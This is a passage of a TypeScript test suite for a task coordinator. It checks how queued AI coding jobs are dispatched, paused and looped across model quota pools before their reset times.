              name: 'repo-1',
              path: path.join(dir, 'repo-1'),
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const item = coordinator.queue.createBacklogTask({
            title: 'Staged item',
            prompt: 'Wait for Run Backlog',
            repositoryId: 'repo-1',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini',
              remainingFraction: 0.9,
              resetTime: new Date(Date.now() + 2 * 3600 * 1000).toISOString(),
              hoursUntilReset: 2,
              models: ['gemini-4-hydrogen'],
            },
          ];

          // Manual mode is the default: autonomous ticks leave staged backlog untouched.
          coordinator.onQuotaUpdated(snapshots);
          assert.equal(coordinator.isBacklogRunArmed(), false);
          assert.equal((await coordinator.triggerEligibleAutonomousTasks(snapshots)).length, 0);
          assert.equal(coordinator.queue.getBacklogTask(item.id)?.status, 'pending');

          // Arming Run Backlog drains immediately and stays armed until settled.
          const armed = await coordinator.setBacklogRunArmed(true);
          assert.equal(armed.armed, true);
          assert.equal(armed.spawnedCount, 1);
          assert.equal(coordinator.isBacklogRunArmed(), true);

          const activeTasks = coordinator.queue.listActiveBacklogTasks();
          assert.equal(activeTasks.length, 1);
          await coordinator.reportTaskStatus(activeTasks[0]!.id, {
            status: 'completed',
            durationMs: 100,
          });

          // Once active tasks settle and nothing unblocked remains, the next tick auto-disarms.
          await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(coordinator.isBacklogRunArmed(), false);

          // Manual stop disarms immediately even while items remain pending.
          coordinator.queue.createBacklogTask({
            title: 'Second staged item',
            prompt: 'Hold',
            repositoryId: 'repo-1',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });
          const stopped = await coordinator.setBacklogRunArmed(false);
          assert.equal(stopped.armed, false);
          assert.equal(coordinator.isBacklogRunArmed(), false);
        }
      );
    });

    it('quenches autonomous tasks when manual dispatch occurred within past 2 hours', async () => {
      return withCoordinator(
        'orch_quench_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              cloneUrl: 'https://github.com/OtterBoops/agylity',
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          coordinator.queue.createRoutineTask({
            title: 'Routine 1',
            prompt: 'Work',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });

          coordinator.setLastManualDispatchAt(Date.now() - 30 * 60 * 1000);

          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime: '2026-11-08T01:30:44Z',
              hoursUntilReset: 1,
              models: ['Claude Sonnet'],
            },
          ];

          const spawned = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(spawned.length, 0);

          coordinator.setLastManualDispatchAt(Date.now() - 2.5 * 3600 * 1000);
          const spawnedAfterQuench = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(spawnedAfterQuench.length, 1);
          assert.equal(spawnedAfterQuench[0]?.tier, 'routine');
        }
      );
    });

    it('respects autonomyQuenchMinutes=0 for automatic quench while honoring manual pause and clear', async () => {
      return withCoordinator(
        'orch_quench_cfg_',
        (dir) => ({
          coordinatorEnabled: true,
          autonomyQuenchMinutes: 0,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const now = Date.now();
          coordinator.setLastManualDispatchAt(now);
          assert.equal(coordinator.getAutonomyQuench(now).quenched, false);

          const paused = coordinator.setAutonomyQuench(45, now);
          assert.equal(paused.quenched, true);
          assert.equal(paused.remainingMs, 45 * 60_000);
          assert.ok(paused.until);

          const cleared = coordinator.clearAutonomyQuench(now);
          assert.equal(cleared.quenched, false);
          assert.equal(cleared.remainingMs, 0);
          assert.equal(cleared.until, null);
          assert.equal(coordinator.getAutonomyQuench(now).quenched, false);
        }
      );
    });

    it('auto-triggers eligible routine tasks when pool reset is imminent and dedupes per cycle', async () => {
      return withCoordinator(
        'orch_routine_sched_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              cloneUrl: 'https://github.com/OtterBoops/agylity',
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const rt = coordinator.queue.createRoutineTask({
            title: 'Claude Pre-Reset Burn',
            prompt: 'Audit code and test',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'medium' }],
            triggerBeforeResetHours: 12,
          });

          const resetTime = '2026-11-08T01:30:44Z';

          const farSnapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 15,
              models: ['Claude Sonnet'],
            },
          ];
          const spawnedFar = await coordinator.triggerEligibleRoutines(farSnapshots);
          assert.equal(spawnedFar.length, 0);
          assert.equal(coordinator.queue.getRoutineTask(rt.id)?.lastTriggeredResetTime, undefined);

          const imminentSnapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];
          const spawned = await coordinator.triggerEligibleRoutines(imminentSnapshots);
          assert.equal(spawned.length, 1);
          const task = spawned[0]!;
          assert.equal(task.tier, 'routine');
          assert.equal(task.originId, rt.id);
          assert.equal(task.model, 'claude-sonnet-5-5');
          // The routine's own window already gated the spawn, so the queue must hand it out at once rather than re-check it against the global pre-reset window at claim time.
          assert.equal(task.scheduleMode, 'immediate');
          assert.equal(task.status, 'queued');

          const updatedRt = coordinator.queue.getRoutineTask(rt.id);
          assert.equal(updatedRt?.lastTriggeredResetTime, resetTime);
          assert.equal(updatedRt?.lastTaskId, task.id);

          const recheck = await coordinator.triggerEligibleRoutines(imminentSnapshots);
          assert.equal(recheck.length, 0);
        }
      );
    });

    it('refuses to dispatch a routine whose model maps to no pool instead of failing open to gemini', async () => {
      return withCoordinator(
        'orch_routine_unmapped_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [{ id: 'agylity', name: 'agylity', path: dir, defaultBranch: 'main' }],
        }),
        async ({ coordinator }) => {
          const unmapped = coordinator.queue.createRoutineTask({
            title: 'Unmapped model',
            prompt: 'Sweep the repo',
            repositoryId: 'agylity',
            cascade: [{ model: 'quantum-9-turbo', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });
          const mapped = coordinator.queue.createRoutineTask({
            title: 'Mapped model',
            prompt: 'Sweep the repo',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            triggerBeforeResetHours: 12,
          });

          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini 4 Argon',
              remainingFraction: 0.9,
              resetTime: new Date(Date.now() + 5 * 3600_000).toISOString(),
              hoursUntilReset: 5,
              models: ['Gemini 4 Argon'],
            },
          ];

          assert.equal(
            coordinator.computeRoutineEligibility(unmapped, snapshots).state,
            'pool_disabled'
          );
          assert.equal(coordinator.computeRoutineEligibility(mapped, snapshots).state, 'ready');

          const spawned = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(spawned.length, 1);
          assert.equal(spawned[0]!.originId, mapped.id);
          assert.equal(coordinator.computeRoutineEligibility(mapped, snapshots).state, 'running');
        }
      );
    });

    it('reads the latest run of the pool a routine cycle is evaluating, not any pool', async () => {
      return withCoordinator(
        'orch_routine_pool_key_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [{ id: 'agylity', name: 'agylity', path: dir, defaultBranch: 'main' }],
        }),
        async ({ coordinator }) => {
          coordinator.queue.createRoutineTask({
            title: 'Multi-pool routine',
            prompt: 'Sweep the repo',
            repositoryId: 'agylity',
            cascade: [
              { model: 'claude-sonnet-5-5', effort: 'high' },
              { model: 'gemini-4-hydrogen', effort: 'medium' },
            ],
            triggerBeforeResetHours: 12,
          });

          const claudeReset = '2026-11-08T01:30:44Z';
          const geminiReset = '2026-11-09T01:30:44Z';
          const claudePool = (hoursUntilReset: number): QuotaSnapshot => ({
            poolId: 'claude:claude-sonnet-5-5',
            poolGroup: 'claude',
            displayName: 'Claude (suffixed pool id)',
            remainingFraction: 0.9,
            resetTime: claudeReset,
            hoursUntilReset,
            models: ['Claude Sonnet 5.5'],
          });
          const geminiPool = (hoursUntilReset: number): QuotaSnapshot => ({
            poolId: 'gemini',
            poolGroup: 'gemini',
            displayName: 'Gemini 4 Argon',
            remainingFraction: 0.9,
            resetTime: geminiReset,
            hoursUntilReset,
            models: ['Gemini 4 Argon'],
          });

          const first = await coordinator.triggerEligibleRoutines([claudePool(5), geminiPool(48)]);
          assert.equal(first.length, 1);
          assert.equal(first[0]!.model, 'claude-sonnet-5-5');
          await coordinator.reportTaskStatus(first[0]!.id, { status: 'failed', error: 'boom' });

          const second = await coordinator.triggerEligibleRoutines([claudePool(48), geminiPool(5)]);
          assert.equal(second.length, 1);
          assert.equal(second[0]!.model, 'gemini-4-hydrogen');
          await coordinator.reportTaskStatus(second[0]!.id, {
            status: 'completed',
            durationMs: 10,
          });

          // Claude's cycle comes back around inside the same reset: it must stay burned because claude's own run failed. The completed gemini run belongs to another pool and must not re-arm claude's cycle.
          const third = await coordinator.triggerEligibleRoutines([claudePool(5), geminiPool(48)]);
          assert.equal(third.length, 0);
        }
      );
    });

    it('loops a routine sequentially inside one reset cycle after the previous run completed', async () => {
      return withCoordinator(
        'orch_routine_loop_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const rt = coordinator.queue.createRoutineTask({
            title: 'Claude Pre-Reset Loop',
            prompt: 'Keep burning quota',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
            minHeadroomPercent: 10,
          });

          const resetTime = '2026-11-08T01:30:44Z';
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const first = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(first.length, 1);
          const firstTask = first[0]!;
          assert.equal(coordinator.queue.getRoutineTask(rt.id)?.lastTriggeredResetTime, resetTime);

          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);

          await coordinator.reportTaskStatus(firstTask.id, { status: 'completed' });

          const second = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(second.length, 1);
          const secondTask = second[0]!;
          assert.notEqual(secondTask.id, firstTask.id);
          assert.equal(secondTask.originId, rt.id);
          assert.equal(secondTask.tier, 'routine');
          assert.equal(coordinator.queue.getRoutineTask(rt.id)?.lastTaskId, secondTask.id);

          await coordinator.reportTaskStatus(secondTask.id, { status: 'completed' });
          const third = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(third.length, 1);
        }
      );
    });

    it('announces the burn kick once per reset cycle and never pings the owner', async () => {
      return withTempDir('orch_routine_burn_kick_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));
        try {
          const configStore = new ConfigStore(db, {
            coordinatorEnabled: true,
            defaultDispatchModel: 'claude-sonnet-5-5',
            poolGroupPolicies: {
              claude: { alertsEnabled: true, dispatchEnabled: true },
              gemini: { alertsEnabled: true, dispatchEnabled: true },
            },
            repositories: [
              {
                id: 'agylity',
                name: 'OtterBoops/agylity',
                path: dir,
                defaultBranch: 'main',
              },
            ],
          });

          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore,
            notifier: {
              channelName: 'test',
              initialize: async () => {},
              notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
              notifyDispatchStatus: async () => {},
              notifyInfo: async (notice) => {
                notices.push(notice);
              },
              shutdown: async () => {},
            },
          });

          coordinator.queue.createRoutineTask({
            title: 'Claude Pre-Reset Loop',
            prompt: 'Keep burning quota',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
            minHeadroomPercent: 10,
          });

          const resetTime = '2026-11-08T01:30:44Z';
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const first = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(first.length, 1);
          assert.equal(notices.length, 1);
          assert.match(notices[0]!.title, /Pre-reset burn started/);
          assert.equal(notices[0]!.poolGroup, 'claude');
          assert.equal(notices[0]!.resetTime, resetTime);
          assert.match(notices[0]!.message, /Routine #1/);

          await coordinator.reportTaskStatus(first[0]!.id, { status: 'completed' });
          const second = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(second.length, 1);
          assert.equal(notices.length, 1);

          await coordinator.reportTaskStatus(second[0]!.id, { status: 'completed' });
          const nextCycle: QuotaSnapshot[] = [
            {
              ...snapshots[0]!,
              resetTime: '2026-11-09T01:30:44Z',
            },
          ];
          const third = await coordinator.triggerEligibleRoutines(nextCycle);
          assert.equal(third.length, 1);
          assert.equal(notices.length, 2);
          assert.equal(notices[1]!.resetTime, '2026-11-09T01:30:44Z');
        } finally {
          db.close();
        }
      });
    });

    it('re-arms the routine and its burn kick when an early reset names a suffixed pool id', async () => {
      return withTempDir('orch_routine_early_reset_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));
        try {
          const configStore = new ConfigStore(db, {
            coordinatorEnabled: true,
            defaultDispatchModel: 'claude-sonnet-5-5',
            poolGroupPolicies: {
              claude: { alertsEnabled: true, dispatchEnabled: true },
              gemini: { alertsEnabled: true, dispatchEnabled: true },
            },
            repositories: [
              { id: 'agylity', name: 'OtterBoops/agylity', path: dir, defaultBranch: 'main' },
            ],
          });

          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore,
            notifier: {
              channelName: 'test',
              initialize: async () => {},
              notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
              notifyDispatchStatus: async () => {},
              notifyInfo: async (notice) => {
                notices.push(notice);
              },
              shutdown: async () => {},
            },
          });

          coordinator.queue.createRoutineTask({
            title: 'Claude Pre-Reset Loop',
            prompt: 'Keep burning quota',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
            minHeadroomPercent: 10,
          });

          const resetTime = '2026-11-08T01:30:44Z';
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const first = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(first.length, 1);
          // A failed run burns the cycle, so the pool's stamp is what suppresses a retry.
          await coordinator.reportTaskStatus(first[0]!.id, { status: 'failed', error: 'boom' });
          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);

          coordinator.onEarlyQuotaReset([
            {
              poolId: 'claude:claude-sonnet-5-5',
              previousRemainingFraction: 0.1,
              remainingFraction: 0.9,
              previousResetTime: resetTime,
              resetTime,
            },
          ]);

          const rearmed = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(rearmed.length, 1);
          assert.equal(notices.length, 2);
        } finally {
          db.close();
        }
      });
    });

    it('holds one active routine task across queued, claimed and executing states', async () => {
      return withCoordinator(
        'orch_routine_single_active_',
        {
          coordinatorEnabled: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
        },
        async ({ coordinator }) => {
          const rt = coordinator.queue.createRoutineTask({
            title: 'Claude Dedup',
            prompt: 'Burn quota once at a time',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });

          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              // A pre_reset dispatch expires with its window, so the fixture deadline must be live.
              resetTime: new Date(Date.now() + 10 * 3600_000).toISOString(),
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const spawned = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(spawned.length, 1);
          const taskId = spawned[0]!.id;
          assert.equal(spawned[0]!.originId, rt.id);

          const claimed = coordinator.queue.claimNext({
            runnerId: 'runner-test',
            runnerName: 'test',
          });
          assert.equal(claimed?.id, taskId);
          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);

          coordinator.queue.updateTaskStatus(taskId, {
            status: 'executing',
            runnerId: 'runner-test',
          });
          assert.equal(coordinator.queue.getTask(taskId)?.status, 'executing');
          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);
        }
      );
    });

    it('stops looping for the reset cycle once a run fails or is cancelled', async () => {
      return withCoordinator(
        'orch_routine_fail_stop_',
        {
          coordinatorEnabled: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
        },
        async ({ coordinator }) => {
          const resetTime = '2026-11-08T01:30:44Z';
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const failing = coordinator.queue.createRoutineTask({
            title: 'Claude Fail Stop',
            prompt: 'Fail once',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });
          const firstRun = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(firstRun.length, 1);
          await coordinator.reportTaskStatus(firstRun[0]!.id, {
            status: 'failed',
            error: 'boom',
          });

          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);
          assert.equal(coordinator.queue.getRoutineTask(failing.id)?.lastTaskId, firstRun[0]!.id);

          coordinator.queue.updateRoutineTask(failing.id, { enabled: false });
          const cancelled = coordinator.queue.createRoutineTask({
            title: 'Claude Cancel Stop',
            prompt: 'Cancel once',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });
          const cancelRun = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(cancelRun.length, 1);
          assert.equal(cancelRun[0]!.originId, cancelled.id);
          await coordinator.cancelTask(cancelRun[0]!.id);
          assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);

          const nextCycle: QuotaSnapshot[] = [
            {
              ...snapshots[0]!,
              resetTime: '2026-11-09T01:30:44Z',
            },
          ];
          const afterReset = await coordinator.triggerEligibleRoutines(nextCycle);
          assert.equal(afterReset.length, 1);
          assert.equal(afterReset[0]!.originId, cancelled.id);
        }
      );
    });

    it('skips disabled routine tasks or pools with disabled dispatch', async () => {
      return withCoordinator(
        'orch_routine_disabled_',
        {
          coordinatorEnabled: true,
          poolGroupPolicies: {
            claude: { dispatchEnabled: false, alertsEnabled: true },
            gemini: { dispatchEnabled: true, alertsEnabled: true },
          },
        },
        async ({ coordinator }) => {
          coordinator.queue.createRoutineTask({
            title: 'Claude Burn',
            prompt: 'Audit code',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
            enabled: true,
          });

          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime: '2026-11-08T01:30:44Z',
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
          ];

          const spawned = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(spawned.length, 0);
        }
      );
    });

    const routineFixture = () => {
      const { dir, cleanup } = makeTempDir('orch_routine_batch2_');
      const db = new AppDatabase(path.join(dir, 'test.db'));
      const configStore = new ConfigStore(db, {
        coordinatorEnabled: true,
        defaultDispatchModel: 'claude-sonnet-5-5',
        poolGroupPolicies: {
          claude: { alertsEnabled: true, dispatchEnabled: true },
          gemini: { alertsEnabled: true, dispatchEnabled: true },
        },
        repositories: [
          {
            id: 'agylity',
            name: 'OtterBoops/agylity',
            path: dir,
            cloneUrl: 'https://github.com/OtterBoops/agylity',
            defaultBranch: 'main',
          },
        ],
      });
      return { db, cleanup, coordinator: new Coordinator({ configStore }) };
    };

    const poolSnapshot = (
      poolGroup: 'claude' | 'gemini',
      hoursUntilReset: number,
      remainingFraction: number
    ): QuotaSnapshot => ({
      poolId: poolGroup,
      poolGroup,
      displayName: `${poolGroup} models`,
      remainingFraction,
      resetTime: '2026-11-08T01:30:44Z',
      hoursUntilReset,
      models: [],
    });

    it('dispatches one routine per pool group inside a single autonomous tick', async () => {
      const { db, cleanup, coordinator } = routineFixture();
      try {
        const claudeRoutine = coordinator.queue.createRoutineTask({
          title: 'Claude Burn',
          prompt: 'Burn the claude pool',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const argonRoutine = coordinator.queue.createRoutineTask({
          title: 'Argon Burn',
          prompt: 'Burn the argon pool',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const spawned = await coordinator.triggerEligibleAutonomousTasks([
          poolSnapshot('claude', 10, 0.5),
          poolSnapshot('gemini', 8, 0.6),
        ]);

        // One slot per group: both pools inside their window must both fire, not just the first.
        assert.equal(spawned.length, 2);
        assert.deepEqual(spawned.map((t) => t.poolGroup).sort(), ['claude', 'gemini'].sort());
        assert.deepEqual(
          spawned.map((t) => t.originId).sort(),
          [claudeRoutine.id, argonRoutine.id].sort()
        );
        assert.equal(
          spawned.every((t) => t.tier === 'routine'),
          true
        );
      } finally {
        db.close();
        cleanup();
      }
    });

    it('orders routine candidates least-recently-triggered first so a fast loop cannot starve its neighbour', async () => {
      const { db, cleanup, coordinator } = routineFixture();
      try {
        const firstInOrder = coordinator.queue.createRoutineTask({
          title: 'First In Order',
          prompt: 'Burn quota first',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const secondInOrder = coordinator.queue.createRoutineTask({
          title: 'Second In Order',
          prompt: 'Burn quota second',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const snapshots = [poolSnapshot('claude', 10, 0.5)];

        const firstTick = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(firstTick.length, 1);
        assert.equal(firstTick[0]!.originId, firstInOrder.id);

        // A completed run re-arms its own cycle, so only run recency can move the slot onward.
        await coordinator.reportTaskStatus(firstTick[0]!.id, { status: 'completed' });
        assert.equal(
          coordinator.queue.getRoutineTask(firstInOrder.id)?.lastTriggeredResetTime,
          '2026-11-08T01:30:44Z'
        );

        const secondTick = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(secondTick.length, 1);
        assert.equal(secondTick[0]!.originId, secondInOrder.id);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('computes every routine eligibility state from live pool telemetry', async () => {
      const { db, cleanup, coordinator } = routineFixture();
      try {
        const disabled = coordinator.queue.createRoutineTask({
          title: 'Disabled Routine',
          prompt: 'Never dispatches',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          enabled: false,
        });
        assert.equal(
          coordinator.computeRoutineEligibility(disabled, [poolSnapshot('claude', 1, 0.9)]).state,
          'disabled'
        );

        // Its own pool group, so the 10h claude snapshot below cannot make it dispatchable.
        const waiting = coordinator.queue.createRoutineTask({
          title: 'Waiting Routine',
          prompt: 'Waits for the window',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          triggerBeforeResetHours: 12,
        });
        assert.equal(
          coordinator.computeRoutineEligibility(waiting, [poolSnapshot('gemini', 15, 0.9)]).state,
          'waiting_window'
        );

        const starved = coordinator.queue.createRoutineTask({
          title: 'Starved Routine',
          prompt: 'No headroom left',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
          minHeadroomPercent: 10,
        });
        assert.equal(
          coordinator.computeRoutineEligibility(starved, [poolSnapshot('claude', 10, 0.05)]).state,
          'low_headroom'
        );

        const ready = coordinator.queue.createRoutineTask({
          title: 'Ready Routine',
          prompt: 'Eligible right now',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          triggerBeforeResetHours: 12,
        });
        assert.equal(
          coordinator.computeRoutineEligibility(ready, [poolSnapshot('gemini', 10, 0.5)]).state,
          'ready'
        );

        // One dispatch slot per pool group, so the routines asserted above must not compete for the merged Gemini slot the rest of this test drives.
        coordinator.queue.updateRoutineTask(waiting.id, { enabled: false });
        coordinator.queue.updateRoutineTask(ready.id, { enabled: false });

        assert.equal(
          (await coordinator.triggerEligibleRoutines([poolSnapshot('claude', 10, 0.05)])).length,
          0
        );

        const settled = coordinator.queue.createRoutineTask({
          title: 'Settled Routine',
          prompt: 'Already burned this cycle',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const settledRun = await coordinator.triggerEligibleRoutines([
          poolSnapshot('gemini', 10, 0.5),
        ]);
        assert.equal(settledRun.length, 1);
        assert.equal(settledRun[0]!.originId, settled.id);

        // Re-read the record: the cycle stamp lives in the queue, not in the create() return value.
        const readSettled = () => coordinator.queue.getRoutineTask(settled.id)!;

        // A productive run re-arms its own cycle, so the loop is still entitled to the next slot.
        await coordinator.reportTaskStatus(settledRun[0]!.id, { status: 'completed' });
        assert.equal(
          coordinator.computeRoutineEligibility(readSettled(), [poolSnapshot('gemini', 10, 0.5)])
            .state,
          'ready'
        );

        // A no_changes run burns the cycle: there is nothing left for this reset to spend.
        const loopRun = await coordinator.triggerEligibleRoutines([
          poolSnapshot('gemini', 10, 0.5),
        ]);
        assert.equal(loopRun.length, 1);
        assert.notEqual(loopRun[0]!.id, settledRun[0]!.id);
        await coordinator.reportTaskStatus(loopRun[0]!.id, { status: 'no_changes' });
        assert.equal(
          coordinator.computeRoutineEligibility(readSettled(), [poolSnapshot('gemini', 10, 0.5)])
            .state,
          'cycle_complete'
        );

        const failing = coordinator.queue.createRoutineTask({
          title: 'Failing Routine',
          prompt: 'Failed this cycle',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });
        const failedRun = await coordinator.triggerEligibleRoutines([
          poolSnapshot('gemini', 10, 0.5),
        ]);
        assert.equal(failedRun.length, 1);
        assert.equal(failedRun[0]!.originId, failing.id);

        await coordinator.reportTaskStatus(failedRun[0]!.id, {
          status: 'failed',
          error: 'runner exited 1',
        });
        const failedStatus = coordinator.computeRoutineEligibility(
          coordinator.queue.getRoutineTask(failing.id)!,
          [poolSnapshot('gemini', 10, 0.5)]
        );
        assert.equal(failedStatus.state, 'cycle_failed');
        assert.match(failedStatus.detail, /last run failed/);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('streams the runner output tail into a running task on heartbeat', () => {
      const { db, cleanup, coordinator } = routineFixture();
      try {
        const task = coordinator.queue.enqueue({
